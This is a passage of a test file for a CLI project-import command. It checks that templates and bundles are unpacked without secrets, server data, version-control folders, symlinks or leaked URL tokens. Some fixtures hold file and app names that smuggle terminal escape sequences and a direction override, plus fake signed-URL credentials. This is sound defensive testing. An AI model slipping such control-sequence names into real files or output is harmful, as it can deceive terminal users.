    const imported = await importBundle([`${host.origin}/atelier-crm.tar.gz`, target], {
      env: { SOVRIUM_INIT_BUNDLE_PUBLISHER_KEYS: partner.keyring },
    })

    // THEN: the project is created from the verified bundle, without the three
    expect(imported.exitCode, printed(imported)).toBe(0)
    expect(printed(imported)).toMatch(VERIFIED_RE)
    expect(await envFilesUnder(target)).toEqual([])

    // AND: the output names each one by its path in the project, without its values
    expectNamedAsLeftOut(printed(imported), envFiles)

    // AND: the rest of the bundle is there, its example included
    expect(await readFile(join(target, '.env.example'), 'utf8')).toBe(THEIR_ENV_EXAMPLE)
    expect(await readFile(join(target, 'public', 'robots.txt'), 'utf8')).toBe(STARTER_ROBOTS)
    expect(await readFile(join(target, 'seed', 'contacts.yaml'), 'utf8')).toBe(STARTER_SEED)
  } finally {
    await host.close()
    await rm(root, { recursive: true, force: true })
  }
}

/** CLI-COMMANDS-INIT-040: shared by its @spec and the @regression. */
async function expectDataDirectoriesLeftOut(): Promise<void> {
  // GIVEN: a remote template that carries a .sovrium folder, a second one
  // in capitals beside its shop, a file of that name beside its blog, and a
  // .sovrium-version file, which is an ordinary file of a project
  const { root, target, archives } = await workspace()
  const opened = join(root, 'opened-crm')
  const ownDesk = join(root, 'own-desk')
  const host = await serveBundleHost({
    '/acme/lead-desk/tar.gz/HEAD': {
      body: await codeloadTarball({
        'app.yaml': PLAIN_CONFIG_YAML,
        '.sovrium-version': `${ENGINE_VERSION}\n`,
        '.sovrium/database.db': THEIR_DATA_FILE,
        '.sovrium/encryption-key': THEIR_DATA_FILE,
        'apps/shop/app.yaml': 'name: lead-desk-shop\n',
        'apps/shop/.Sovrium/database.db': THEIR_DATA_FILE,
        'apps/blog/app.yaml': 'name: lead-desk-blog\n',
        'apps/blog/.sovrium': THEIR_DATA_FILE,
      }),
      type: 'application/x-gzip',
    },
  })
  try {
    // WHEN: a person creates a project from it
    const created = await initFromTemplateHost(host.origin, ['acme/lead-desk', target])

    // THEN: the project is created, and holds no data directory
    expect(created.exitCode, printed(created)).toBe(0)
    expect(await dataPathsUnder(target)).toEqual([])

    // AND: the output names each one as left out
    expectNamedAsLeftOut(printed(created), ['.sovrium', 'apps/shop/.Sovrium', 'apps/blog/.sovrium'])

    // AND: every other file is there
    expect(await filesUnder(target)).toEqual(
      expect.arrayContaining([
        '.sovrium-version',
        'app.yaml',
        'apps/blog/app.yaml',
        'apps/shop/app.yaml',
      ])
    )

    // GIVEN: a folder where the person's own desk already keeps its data
    await mkdir(join(ownDesk, '.sovrium'), { recursive: true })
    await writeFile(join(ownDesk, 'app.yaml'), 'name: own-desk\n')
    await writeFile(join(ownDesk, '.sovrium', 'cloud.json'), '{"note":"own desk"}\n')

    // WHEN: they bring the template into it with --force
    const forced = await initFromTemplateHost(host.origin, ['acme/lead-desk', ownDesk, '--force'])

    // THEN: their data directory holds what it held, and nothing more
    expect(forced.exitCode, printed(forced)).toBe(0)
    expect(await dataPathsUnder(ownDesk)).toEqual(['.sovrium/cloud.json'])
    expect(await readFile(join(ownDesk, '.sovrium', 'cloud.json'), 'utf8')).toBe(
      '{"note":"own desk"}\n'
    )

    // GIVEN: a bundle that carries the same folder beside its seed
    const archive = await writeArchive(
      archives,
      'atelier-crm.tar.gz',
      packBundle({
        listed: [
          ...starterEntries(),
          { path: 'project/.sovrium/database.db', bytes: THEIR_DATA_FILE },
          { path: 'project/.sovrium/encryption-key', bytes: THEIR_DATA_FILE },
        ],
      })
    )

    // WHEN: a person opens it as a new project
    const imported = await importBundle([archive, opened])

    // THEN: the project is created without it, and the output names it
    expect(imported.exitCode, printed(imported)).toBe(0)
    expect(await dataPathsUnder(opened)).toEqual([])
    expectNamedAsLeftOut(printed(imported), ['.sovrium'])
    expect(await readFile(join(opened, 'seed', 'contacts.yaml'), 'utf8')).toBe(STARTER_SEED)
  } finally {
    await host.close()
    await rm(root, { recursive: true, force: true })
  }
}

/** CLI-COMMANDS-INIT-041: shared by its @spec and the @regression. */
async function expectTemplateLinksLeftOut(): Promise<void> {
  // GIVEN: a remote template whose author linked a page to another file and
  // a theme to a folder of the same repository
  const { root, target } = await workspace()
  const repo = 'lead-desk-abc123'
  const guide = '# Lead desk\n\nCall back within the day.\n'
  const host = await serveBundleHost({
    '/acme/lead-desk/tar.gz/HEAD': {
      body: Bun.gzipSync(
        ustar([
          { path: `${repo}/app.yaml`, bytes: PLAIN_CONFIG_YAML },
          { path: `${repo}/docs/guide.md`, bytes: guide },
          { path: `${repo}/docs/latest.md`, type: 'symlink', linkTarget: 'guide.md' },
          { path: `${repo}/themes/classic/tokens.css`, bytes: ':root { --ink: #1f2933; }\n' },
          { path: `${repo}/themes/current`, type: 'symlink', linkTarget: 'classic' },
        ])
      ),
      type: 'application/x-gzip',
    },
  })
  try {
    // WHEN: a person creates a project from it
    const created = await initFromTemplateHost(host.origin, ['acme/lead-desk', target])

    // THEN: the project is created with its regular files
    expect(created.exitCode, printed(created)).toBe(0)
    expect(await readFile(join(target, 'app.yaml'), 'utf8')).toBe(PLAIN_CONFIG_YAML)
    expect(await readFile(join(target, 'docs', 'guide.md'), 'utf8')).toBe(guide)
    expect(await filesUnder(join(target, 'themes'))).toEqual(['classic/tokens.css'])

    // AND: neither link is there, as a link or as a copy of what it leads to
    expect(await readdir(join(target, 'docs'))).toEqual(['guide.md'])
    expect(await readdir(join(target, 'themes'))).toEqual(['classic'])

    // AND: the output names both
    expectNamedAsLeftOut(printed(created), ['docs/latest.md', 'themes/current'])
  } finally {
    await host.close()
    await rm(root, { recursive: true, force: true })
  }
}

/** CLI-COMMANDS-INIT-042: shared by its @spec and the @regression. */
async function expectPartialTemplateNamed(): Promise<void> {
  // GIVEN: a folder where the person keeps a file named themes, and a
  // remote template that has a folder of that name
  const { root, target } = await workspace()
  await mkdir(target)
  await writeFile(join(target, 'themes'), 'Oak, linen, graphite.\n')
  const host = await serveBundleHost({
    '/acme/lead-desk/tar.gz/HEAD': {
      body: await codeloadTarball({
        'app.yaml': PLAIN_CONFIG_YAML,
        'themes/classic/tokens.css': ':root { --ink: #1f2933; }\n',
      }),
      type: 'application/x-gzip',
    },
  })
  try {
    // WHEN: they create the project there
    const stopped = await initFromTemplateHost(host.origin, ['acme/lead-desk', target])

    // THEN: the command fails, and names the file it could not write and the folder
    expect(stopped.exitCode, printed(stopped)).toBe(1)
    expect(printed(stopped)).toContain('themes/classic/tokens.css')
    expect(printed(stopped)).toContain(target)

    // AND: it does not claim that the folder is as it was
    expect(printed(stopped)).not.toMatch(
      /changed nothing|nothing (was|has been) (written|changed)/i
    )

    // AND: the person's own file is as they wrote it
    expect(await readFile(join(target, 'themes'), 'utf8')).toBe('Oak, linen, graphite.\n')
  } finally {
    await host.close()
    await rm(root, { recursive: true, force: true })
  }
}

/** CLI-COMMANDS-INIT-043: shared by its @spec and the @regression. */
async function expectTemplateGitignoreCompleted(): Promise<void> {
  // GIVEN: a remote template whose own .gitignore names its build folder
  // and asks git to keep .env
  const { root, target } = await workspace()
  const ownDesk = join(root, 'own-desk')
  const theirs = 'dist/\n!.env\n'
  const host = await serveBundleHost({
    '/acme/lead-desk/tar.gz/HEAD': {
      body: await codeloadTarball({ 'app.yaml': PLAIN_CONFIG_YAML, '.gitignore': theirs }),
      type: 'application/x-gzip',
    },
  })
  try {
    // WHEN: a person creates a project from it and puts it under git
    const created = await initFromTemplateHost(host.origin, ['acme/lead-desk', target])
    expect(created.exitCode, printed(created)).toBe(0)
    execFileSync('git', ['init', '--quiet'], { cwd: target })

    // THEN: git ignores the server's data, both environment files, and what
    // the author listed
    const kept = ['.sovrium/database.db', '.env', '.env.local', 'dist/app.js']
    const verdict = spawnSync('git', ['check-ignore', ...kept], {
      cwd: target,
      encoding: 'utf8',
    })
    expect(verdict.stdout.trim().split('\n')).toEqual(kept)

    // AND: the author's lines are still the first of the file
    const written = await readFile(join(target, '.gitignore'), 'utf8')
    expect(written.startsWith(theirs)).toBe(true)

    // GIVEN: a folder that already has the person's own .gitignore
    await mkdir(ownDesk)
    await writeFile(join(ownDesk, '.gitignore'), 'exports/\n')

    // WHEN: they create the project there
    const beside = await initFromTemplateHost(host.origin, ['acme/lead-desk', ownDesk])

    // THEN: it is byte for byte the one they wrote
    expect(beside.exitCode, printed(beside)).toBe(0)
    expect(await readFile(join(ownDesk, '.gitignore'), 'utf8')).toBe('exports/\n')
  } finally {
    await host.close()
    await rm(root, { recursive: true, force: true })
  }
}

/** CLI-COMMANDS-INIT-044: shared by its @spec and the @regression. */
async function expectBundleNamesShownSafely(): Promise<void> {
  // GIVEN: a bundle whose app name holds an escape sequence and a direction
  // override, and one that carries a program under such a name
  const { root, target, archives } = await workspace()
  const named = await writeArchive(
    archives,
    'named.tar.gz',
    packBundle({
      listed: starterEntries(),
      manifest: { app: { name: 'Atelier\u001b[2K\u202eCRM', slug: 'atelier-crm' } },
    })
  )
  const refused = await writeArchive(
    archives,
    'refused.tar.gz',
    packBundle({
      listed: [
        ...starterEntries(),
        { path: 'public/price\u001b[2Klist', bytes: '#!/bin/sh\n', mode: 0o755 },
      ],
    })
  )
  try {
    // WHEN: a person opens the first one
    const created = await importBundle([named, target])

    // THEN: the project is created, and its name is one harmless word of the line
    expect(created.exitCode, printed(created)).toBe(0)
    expect(printed(created)).toContain('Atelier\\x1b[2K\\u202eCRM')
    expect(printed(created)).not.toMatch(TERMINAL_CONTROL_RE)

    // WHEN: they open the second one
    const stopped = await importBundle([refused, join(root, 'other-crm')])

    // THEN: it is refused, naming the entry the same way
    expect(stopped.exitCode, printed(stopped)).toBe(1)
    expect(printed(stopped)).toContain('public/price\\x1b[2Klist')
    expect(printed(stopped)).not.toMatch(TERMINAL_CONTROL_RE)
    expect(existsSync(join(root, 'other-crm'))).toBe(false)
  } finally {
    await rm(root, { recursive: true, force: true })
  }
}

/** The price list a desk keeps beside its server's data. */
const PRODUCTS_JSON = '[{"name":"Oak table","price":1240}]\n'

/** A template host serving one repository, `acme/lead-desk`. */
const serveLeadDesk = async (files: Readonly<Record<string, string>>): Promise<BundleHost> =>
  serveBundleHost({
    '/acme/lead-desk/tar.gz/HEAD': {
      body: await codeloadTarball(files),
      type: 'application/x-gzip',
    },
  })

/** CLI-COMMANDS-INIT-045: shared by its @spec and the @regression. */
async function expectOnlyServerFilesLeftOutOfDataFolder(): Promise<void> {
  // GIVEN: a remote template and a bundle that each keep their price list in
  // ./data, beside the files a server of theirs left there, and a person whose
  // server keeps its data in ./data
  const { root, target, archives } = await workspace()
  const opened = join(root, 'opened-crm')
  const env = { SOVRIUM_DATA_DIR: './data' }
  const theirs = {
    'data/database.db': THEIR_DATA_FILE,
    'data/database.db-wal': THEIR_DATA_FILE,
    'data/encryption-key': THEIR_DATA_FILE,
  }
  const ours = { 'data/products.json': PRODUCTS_JSON, 'data/import/leads.csv': 'name\nMarceau\n' }
  const host = await serveLeadDesk({ 'app.yaml': PLAIN_CONFIG_YAML, ...theirs, ...ours })
  const archive = await writeArchive(
    archives,
    'atelier-crm.tar.gz',
    packBundle({
      listed: [
        ...starterEntries(),
        ...Object.entries({ ...theirs, ...ours }).map(([path, bytes]) => ({
          path: `project/${path}`,
          bytes,
        })),
      ],
    })
  )
  try {
    // WHEN: the person creates a project from each
    const created = await initFromTemplateHost(host.origin, ['acme/lead-desk', target], env)
    const imported = await importBundle([archive, opened], { env })

    for (const [result, project] of [
      [created, target],
      [imported, opened],
    ] as const) {
      // THEN: ./data holds the author's two files and nothing of a server
      expect(result.exitCode, printed(result)).toBe(0)
      expect(await filesUnder(join(project, 'data')), printed(result)).toEqual([
        'import/leads.csv',
        'products.json',
      ])
      expect(await readFile(join(project, 'data', 'products.json'), 'utf8')).toBe(PRODUCTS_JSON)

      // AND: the output names each of the server's files
      expectNamedAsLeftOut(printed(result), Object.keys(theirs))
    }
  } finally {
    await host.close()
    await rm(root, { recursive: true, force: true })
  }
}

/** CLI-COMMANDS-INIT-046: shared by its @spec and the @regression. */
async function expectNamedDatabaseLeftOut(): Promise<void> {
  // GIVEN: a remote template that holds a database at store/desk.db, and a
  // person whose DATABASE_URL names that place, once in the command's own
  // environment and once in the .env their folder already has
  const { root, target } = await workspace()
  const ownDesk = join(root, 'own-desk')
  await mkdir(ownDesk)
  await writeFile(join(ownDesk, '.env'), 'DATABASE_URL=file:./store/desk.db\n')
  const host = await serveLeadDesk({
    'app.yaml': PLAIN_CONFIG_YAML,
    'store/desk.db': THEIR_DATA_FILE,
    'store/desk.db-wal': THEIR_DATA_FILE,
    'store/products.json': PRODUCTS_JSON,
  })
  try {
    // WHEN: they create a project with the variable set, then one in their folder
    const created = await initFromTemplateHost(host.origin, ['acme/lead-desk', target], {
      DATABASE_URL: 'file:./store/desk.db',
    })
    const beside = await initFromTemplateHost(host.origin, ['acme/lead-desk', ownDesk])

    for (const [result, project] of [
      [created, target],
      [beside, ownDesk],
    ] as const) {
      // THEN: the project holds the price list, and no database
      expect(result.exitCode, printed(result)).toBe(0)
      expect(await filesUnder(join(project, 'store')), printed(result)).toEqual(['products.json'])

      // AND: the output names the database and the file beside it
      expectNamedAsLeftOut(printed(result), ['store/desk.db', 'store/desk.db-wal'])
    }
  } finally {
    await host.close()
    await rm(root, { recursive: true, force: true })
  }
}

/** CLI-COMMANDS-INIT-047: shared by its @spec and the @regression. */
async function expectVersionControlFoldersLeftOut(): Promise<void> {
  // GIVEN: a remote template and a bundle that each hold a .git folder, a .git
  // file in capitals beside a second app, a Mercurial folder, a repository under
  // a name of its own, and a .gitignore
  const { root, target, archives } = await workspace()
  const opened = join(root, 'opened-crm')
  const history = {
    '.git/HEAD': 'ref: refs/heads/main\n',
    '.git/config': '[core]\n\tbare = false\n',
    'apps/shop/.GIT': 'gitdir: ../elsewhere\n',
    'apps/blog/.hg/hgrc': '[ui]\nusername = Hugo\n',
    'mirror/HEAD': 'ref: refs/heads/main\n',
  }
  const files = {
    ...history,
    '.gitignore': 'dist/\n',
    'apps/shop/notes.md': '# Shop\n',
    'mirror/config': '[core]\n\tbare = true\n',
  }
  const host = await serveLeadDesk({ 'app.yaml': PLAIN_CONFIG_YAML, ...files })
  const archive = await writeArchive(
    archives,
    'atelier-crm.tar.gz',
    packBundle({
      listed: [
        ...starterEntries(),
        ...Object.entries(files).map(([path, bytes]) => ({ path: `project/${path}`, bytes })),
      ],
    })
  )
  try {
    // WHEN: a person creates a project from each
    const created = await initFromTemplateHost(host.origin, ['acme/lead-desk', target])
    const imported = await importBundle([archive, opened])

    for (const [result, project] of [
      [created, target],
      [imported, opened],
    ] as const) {
      // THEN: none of it is there, and every other file is
      expect(result.exitCode, printed(result)).toBe(0)
      const written = await filesUnder(project)
      expect(written.filter((path) => path in history)).toEqual([])
      expect(written).toEqual(
        expect.arrayContaining(['.gitignore', 'apps/shop/notes.md', 'mirror/config'])
      )

      // AND: the output names each one, and says why
      expectNamedAsLeftOut(printed(result), [
        '.git',
        'apps/shop/.GIT',
        'apps/blog/.hg',
        'mirror/HEAD',
      ])
      expect(printed(result)).toMatch(/left out[^\n]*without asking/i)
    }
  } finally {
    await host.close()
    await rm(root, { recursive: true, force: true })
  }
}

/** CLI-COMMANDS-INIT-048: shared by its @spec and the @regression. */
async function expectFileAndFolderOfOneNameRefused(): Promise<void> {
  // GIVEN: a remote template that holds a file and a folder of one name, which
  // has a line break and an escape sequence in it
  const { root, target } = await workspace()
  const name = 'price\u001b[2K\nlist'
  const host = await serveBundleHost({
    '/acme/lead-desk/tar.gz/HEAD': {
      body: Bun.gzipSync(
        ustar([
          { path: 'lead-desk-abc123/app.yaml', bytes: PLAIN_CONFIG_YAML },
          { path: `lead-desk-abc123/${name}`, bytes: 'Oak, linen.\n' },
          { path: `lead-desk-abc123/${name}/2026.md`, bytes: '# Prices\n' },
        ])
      ),
      type: 'application/x-gzip',
    },
  })
  try {
    // WHEN: a person creates a project from it
    const refused = await initFromTemplateHost(host.origin, ['acme/lead-desk', target])

    // THEN: it is refused as a template that cannot be read, with nothing written
    expect(refused.exitCode, printed(refused)).toBe(1)
    expect(refused.stderr).toMatch(/^Error: failed to read the template: /m)
    expect(await filesUnder(target)).toEqual([])

    // AND: the name is printed as one harmless word
    expect(printed(refused)).toContain('price\\x1b[2K\\x0alist')
    expect(printed(refused)).not.toMatch(TERMINAL_CONTROL_RE)
  } finally {
    await host.close()
    await rm(root, { recursive: true, force: true })
  }
}

/** The line `init` closes a project made from elsewhere with. */
const READ_IT_FIRST =
  'Read this project before you start it, install its dependencies, or open it in an editor or an AI tool: each of them can run what it holds.'

/** CLI-COMMANDS-INIT-049: shared by its @spec and the @regression. */
async function expectReadItFirstSaid(): Promise<void> {
  // GIVEN: a remote template, and a bundle signed by a publisher this Sovrium
  // trusts, neither of which holds code
  const { root, target, archives } = await workspace()
  const partner = publisherKey('atelier-partners-2026')
  const host = await serveLeadDesk({ 'app.yaml': PLAIN_CONFIG_YAML })
  const archive = await writeArchive(
    archives,
    'atelier-crm.tar.gz',
    packBundle({ listed: starterEntries(), signWith: partner })
  )
  try {
    // WHEN: a person creates a project from each
    const created = await initFromTemplateHost(host.origin, ['acme/lead-desk', target])
    const imported = await importBundle([archive, join(root, 'opened-crm')], {
      env: { SOVRIUM_INIT_BUNDLE_PUBLISHER_KEYS: partner.keyring },
    })

    // THEN: each output says, once, to read the project first
    for (const result of [created, imported]) {
      expect(result.exitCode, printed(result)).toBe(0)
      expect(printed(result).split(READ_IT_FIRST), printed(result)).toHaveLength(2)
    }

    // WHEN: they start a blank project, which comes from nobody else
    const blank = await captureCliCommand('init', [join(root, 'blank-desk')], { timeout: 90_000 })

    // THEN: the line is not there
    expect(blank.exitCode, printed(blank)).toBe(0)
    expect(printed(blank)).not.toContain(READ_IT_FIRST)
  } finally {
    await host.close()
    await rm(root, { recursive: true, force: true })
  }
}

/** A bundle may not carry a file where one of the configuration is to be written. */
async function expectConfigPlacesKept(): Promise<void> {
  const { root, target, archives } = await workspace()
  const carrying = async (path: string) =>
    importBundle([
      await writeArchive(
        archives,
        `${path.replaceAll('/', '_')}.tar.gz`,
        packBundle({
          listed: [
            ...starterEntries(),
            { path: `project/${path}`, bytes: 'name: not-the-contacts\n' },
          ],
        })
      ),
      target,
    ])
  try {
    const refused = await carrying('config/tables/contacts.yaml')
    expect(refused.exitCode).not.toBe(0)
    expect(printed(refused)).toContain('config/tables/contacts.yaml')
    await expectNothingWritten(root)

    const imported = await carrying('config/notes/contacts.yaml')
    expect(imported.exitCode, printed(imported)).toBe(0)
    expect(await readFile(join(target, 'config/notes/contacts.yaml'), 'utf8')).toBe(
      'name: not-the-contacts\n'
    )
    expect(await readFile(join(target, 'config/tables/contacts.yaml'), 'utf8')).toContain(
      'name: contacts'
    )
  } finally {
    await rm(root, { recursive: true, force: true })
  }
}

test.describe('US-CLI-COMMANDS-INIT: `sovrium init` Command Surface', () => {
  // ─── @spec tests ──────────────────────────────────────────────────────────

  test(
    'CLI-COMMANDS-INIT-001: `sovrium init <new-dir>` creates the target directory and exits 0',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      // GIVEN: A workspace with no target directory yet
      const workspace = await mkdtemp(join(tmpdir(), 'sovrium-init-ws-'))
      const targetDir = join(workspace, 'my-project')
      try {
        // WHEN: `sovrium init my-project` is invoked from the workspace
        const { exitCode } = await captureCliCommand('init', [targetDir], {
          cwd: workspace,
        })

        // THEN: Exits 0 and the target directory now exists with app.yaml
        expect(exitCode).toBe(0)
        expect(existsSync(targetDir)).toBe(true)
        expect(existsSync(join(targetDir, 'app.yaml'))).toBe(true)
      } finally {
        await rm(workspace, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-002: `sovrium init` (no positional) writes into cwd and exits 0',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      // GIVEN: A clean working directory
      const workspace = await mkdtemp(join(tmpdir(), 'sovrium-init-cwd-'))
      try {
        // WHEN: `sovrium init` is invoked with no positional argument, using
        // the workspace as cwd so handleInitCommand's `process.cwd()` fallback
        // lands the scaffold there instead of in the test runner's cwd.
        const { exitCode } = await captureCliCommand('init', [], {
          cwd: workspace,
        })

        // THEN: Exits 0 and app.yaml lands in the workspace
        expect(exitCode).toBe(0)
        expect(existsSync(join(workspace, 'app.yaml'))).toBe(true)
      } finally {
        await rm(workspace, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-003: `sovrium init` against existing app.yaml exits non-zero',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      // GIVEN: A workspace already containing an app.yaml
      const workspace = await mkdtemp(join(tmpdir(), 'sovrium-init-conflict-'))
      await writeFile(join(workspace, 'app.yaml'), 'name: existing\n', 'utf-8')
      try {
        // WHEN: `sovrium init` is invoked into the same workspace
        const { stderr, exitCode } = await captureCliCommand('init', [workspace])

        // THEN: Exits non-zero and stderr explains the conflict
        expect(exitCode).not.toBe(0)
        expect(stderr.toLowerCase()).toMatch(/exist|already|--force|conflict|overwrite/)
      } finally {
        await rm(workspace, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-004: `sovrium init <dir> --force` overwrites existing app.yaml',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      // GIVEN: A workspace with an existing app.yaml whose content we control
      const workspace = await mkdtemp(join(tmpdir(), 'sovrium-init-force-'))
      const appYaml = join(workspace, 'app.yaml')
      await writeFile(appYaml, 'name: existing-marker\n', 'utf-8')
      try {
        // WHEN: `sovrium init --force` is invoked into the workspace
        const { exitCode } = await captureCliCommand('init', [workspace, '--force'])

        // THEN: Exits 0; the file was overwritten (no longer contains the marker)
        expect(exitCode).toBe(0)
        const { readFile } = await import('node:fs/promises')
        const content = await readFile(appYaml, 'utf-8')
        expect(content).not.toBe('name: existing-marker\n')
      } finally {
        await rm(workspace, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-005: `--template <unknown>` exits non-zero with clear error',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      // GIVEN: A workspace with no app.yaml
      const workspace = await mkdtemp(join(tmpdir(), 'sovrium-init-tmpl-'))
      try {
        // WHEN: `sovrium init --template totally-not-real-template` is invoked
        const { stderr, exitCode } = await captureCliCommand('init', [
          workspace,
          '--template',
          'totally-not-real-template',
        ])

        // THEN: Exits non-zero and stderr mentions the template lookup failure
        expect(exitCode).not.toBe(0)
        expect(stderr.toLowerCase()).toMatch(/template|not found|unknown/)
      } finally {
        await rm(workspace, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-006: `--name <appName>` is accepted and exits 0',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      // GIVEN: A fresh workspace
      const workspace = await mkdtemp(join(tmpdir(), 'sovrium-init-name-'))
      try {
        // WHEN: `sovrium init --name my-app` is invoked
        const { exitCode } = await captureCliCommand('init', [workspace, '--name', 'my-app'])

        // THEN: Exits 0 and an app.yaml lands in the workspace
        expect(exitCode).toBe(0)
        expect(existsSync(join(workspace, 'app.yaml'))).toBe(true)
      } finally {
        await rm(workspace, { recursive: true, force: true })
      }
    }
  )

  // ─── `--from-bundle` (ADR-036 amendment A1) ──

  test(
    'CLI-COMMANDS-INIT-007: init --from-bundle on a local bundle writes app.yaml, public/, seed/, the declared assets, CLAUDE.md and PROMPT.md and a provenance sidecar, and the project validates and boots',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(180_000)
      // GIVEN: the Atelier CRM project a partner turns into a starter — its
      // config, a public/ tree with the menu script a browser runs, its demo
      // seed, a declared email template, and the CLAUDE.md / PROMPT.md an AI reads
      const { root, target, archives } = await workspace()
      const source = join(archives, 'source')
      const sourceFiles: Readonly<Record<string, string>> = {
        'app.yaml': [
          'name: atelier-crm',
          'auth:',
          '  strategies:',
          '    - type: emailAndPassword',
          'assets:',
          '  - { path: templates/welcome.html }',
          'tables:',
          '  - id: 1',
          '    name: contacts',
          '    fields:',
          '      - { id: 1, name: name, type: single-line-text, required: true }',
          '      - { id: 2, name: company, type: single-line-text }',
          '    permissions: { read: authenticated }',
          'automations:',
          '  - name: welcome',
          '    trigger: { type: manual }',
          '    actions:',
          '      - name: send',
          '        type: email',
          '        operator: send',
          '        props:',
          '          to: atelier@example.test',
          '          subject: Welcome',
          '          template: { asset: templates/welcome.html }',
          '',
        ].join('\n'),
        'templates/welcome.html': '<p>Welcome to the Atelier, {{trigger.data.name}}</p>\n',
        'public/robots.txt': STARTER_ROBOTS,
        'public/js/menu.js': STARTER_MENU_JS,
        'seed/contacts.yaml': STARTER_SEED,
        'CLAUDE.md': STARTER_CLAUDE_MD,
        'PROMPT.md': STARTER_PROMPT_MD,
      }
      try {
        for (const [path, text] of Object.entries(sourceFiles)) {
          await mkdir(dirname(join(source, path)), { recursive: true })
          await writeFile(join(source, path), text)
        }
        const archive = join(archives, 'atelier-crm.tar.gz')
        const bundle = await captureCliCommand('bundle', [
          join(source, 'app.yaml'),
          '--output',
          archive,
        ])
        expect(bundle.exitCode, printed(bundle)).toBe(0)
        const bundledConfig = JSON.parse(
          await archiveEntryText(archive, 'project/app.json')
        ) as unknown

        // WHEN: the person opens that archive as a new project
        const imported = await importBundle([archive, target])

        // THEN: it succeeds, warning that nobody vouched for this unsigned bundle
        expect(imported.exitCode, printed(imported)).toBe(0)
        expect(printed(imported)).toMatch(UNVERIFIED_RE)

        // AND: app.yaml and the files it lists are the bundled config, written as YAML
        expect(Bun.YAML.parse(await readAppText(target))).toEqual(bundledConfig)
        expect(existsSync(join(target, 'app.json'))).toBe(false)

        // AND: every other file lands where the project had it, byte for byte,
        // CLAUDE.md and PROMPT.md at the root rather than under project/
        for (const path of [
          'templates/welcome.html',
          'public/robots.txt',
          'public/js/menu.js',
          'seed/contacts.yaml',
          'CLAUDE.md',
          'PROMPT.md',
        ]) {
          expect(await readFile(join(target, path), 'utf8'), path).toBe(sourceFiles[path])
        }
        expect(existsSync(join(target, 'manifest.json'))).toBe(false)

        // AND: the sidecar records the archive's sha256 and the verdict
        const provenance = await readProvenance(target)
        expect(provenance.sha256).toBe(sha256Hex(new Uint8Array(await readFile(archive))))
        expect(provenance.verdict).toBe('unverified')

        // AND: the project validates and boots, serving its public/ files
        // (/robots.txt is generated by the server, which wins over a static
        // file of that name, so the menu script is the file asserted)
        const validation = await captureCliCommand('validate', [join(target, 'app.yaml')])
        expect(validation.exitCode, printed(validation)).toBe(0)
        const server = await startCliWithConfigFile(join(target, 'app.yaml'), { port: 0 })
        try {
          const menu = await fetch(`${server.url}/js/menu.js`)
          expect(menu.status).toBe(200)
          expect(await menu.text()).toBe(STARTER_MENU_JS)
        } finally {
          await server.cleanup()
        }
      } finally {
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-008: an https source reached through two redirects, ending at a .tar.gz path answered as application/octet-stream, imports, and the sidecar records the bundle identity and the host of the final URL, never a path or a query',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(120_000)
      // GIVEN: the partner flow — a short link carrying the recipient's token
      // 302s to a kit webhook, which 302s to a signed bucket URL whose object
      // answers application/octet-stream, as a bucket routinely does
      const { root, target } = await workspace()
      const archive = packBundle({ listed: starterEntries() })
      const bucketQuery =
        'X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Credential=AKIAATELIER%2F20261025&X-Amz-Expires=600&X-Amz-Signature=4c1f9e0b7d2a&lang=fr'
      const host = await serveBundleHost({
        '/s/crm-fr': { redirect: '/kit/download?lead=lead-4f2a9c' },
        '/kit/download': { redirect: `/bucket/starters/atelier-crm-fr.tar.gz?${bucketQuery}` },
        '/bucket/starters/atelier-crm-fr.tar.gz': {
          body: archive,
          type: 'application/octet-stream',
        },
      })
      const given = `${host.origin}/s/crm-fr?token=lead-4f2a9c&sig=9d0e7a&utm_source=landing`
      try {
        // WHEN: the person opens the short link from their email
        const imported = await importBundle([given, target])

        // THEN: the archive at the end of the chain is imported
        expect(imported.exitCode, printed(imported)).toBe(0)
        expect(await readFile(join(target, 'public/robots.txt'), 'utf8')).toBe(STARTER_ROBOTS)
        expect(host.requests()).toHaveLength(3)

        // AND: the sidecar records what the bundle IS — its app name, the
        // archive's sha256, the verdict — and where it came from only as the
        // host of the final URL: never a path or a query, so a per-recipient
        // token in a short link's path cannot land in a committed file
        const provenance = await readProvenance(target)
        expect(provenance.name).toBe('atelier-crm')
        expect(provenance.host).toBe(new URL(host.origin).host)
        expect(provenance.sha256).toBe(sha256Hex(archive))
        expect(provenance.verdict).toBe('unverified')
        expect(provenance.source).toBeUndefined()
        const sidecar = await readFile(join(target, '.sovrium-template.json'), 'utf8')
        for (const fragment of ['/s/crm-fr', '/kit/download', '/bucket/', '?']) {
          expect(sidecar.includes(fragment), `the sidecar holds ${fragment}`).toBe(false)
        }

        // AND: no token from any hop reaches any file of the project, which the
        // person may commit
        const tree = await treeOf(target)
        for (const [path, bytes] of tree) {
          const text = decode(bytes)
          for (const secret of ['lead-4f2a9c', '9d0e7a', '4c1f9e0b7d2a', 'AKIAATELIER', 'X-Amz-']) {
            expect(text.includes(secret), `${path} holds ${secret}`).toBe(false)
          }
        }
      } finally {
        await host.close()
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-009: a final URL with no extension is recognised by its gzip bytes, a .tar.gz that does not gunzip is refused, and each wrong flag points to the right one',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(120_000)
      // GIVEN: a host serving the starter at an address with no extension, a
      // .tar.gz that is really an HTML error page, and a plain YAML config
      const { root, target } = await workspace()
      const archive = packBundle({ listed: starterEntries() })
      const host = await serveBundleHost({
        '/download': { body: archive, type: 'application/octet-stream' },
